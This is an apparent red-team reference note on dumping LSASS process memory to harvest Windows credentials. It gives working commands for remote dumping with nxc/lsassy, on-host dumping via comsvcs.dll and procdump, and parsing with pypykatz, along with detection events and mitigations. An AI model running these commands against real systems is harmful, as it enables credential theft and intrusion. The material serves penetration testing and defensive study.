---
note_id: AD-3-04
title: "LSASS memory dumping"
type: technique
phase: cred
mitre: [T1003.001]
impact_tier: standard
state_modifying: false
tools: [mimikatz]
canvas_node_id: bdc3bc44837a
tags: [active-directory, technique, phase/cred, mitre/T1003.001]
---

# LSASS memory dumping

**MITRE:** `T1003.001`  |  **Phase:** `cred`  |  **Tools:** `mimikatz`
> **Detection:** Sysmon EID 10 — process access to lsass.exe.

---

### Affected object / attribute
**LSASS process memory** on a host.

### Concept (deep)
LSASS holds NT hashes, Kerberos tickets, and (if WDigest) cleartext. Local admin can dump via `comsvcs.dll`/`procdump`; remote tooling (`lsassy`, `nanodump`) avoids dropping files.

### Commands
```bash
# ── Remote LSASS dump ────────────────────────────────────────────────
nxc smb 10.10.10.5 -u administrator -p 'Password123!' -M lsassy

# ── On host (comsvcs) ────────────────────────────────────────────────
rundll32 comsvcs.dll, MiniDump <lsass_pid> C:\temp\lsass.dmp full
pypykatz lsa minidump lsass.dmp

# ── procdump ─────────────────────────────────────────────────────────
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

### Detection
**4656/4663** handle access to `lsass.exe`; **Sysmon 10** (`GrantedAccess 0x1010/0x1410`); enable **Credential Guard/LSA protection**.

---

## Connections
- **Parent MOC:** [[03 - Credential Access]]
- **Upstream / Prerequisites:** [[M2 - Domain Foothold]] *(local admin)*
- **Downstream / Next Steps:** [[NTDS.dit extraction]] *(DA creds)*
- **Tools Used:** [[mimikatz]]
- **Visual Map:** [[AD.canvas]]
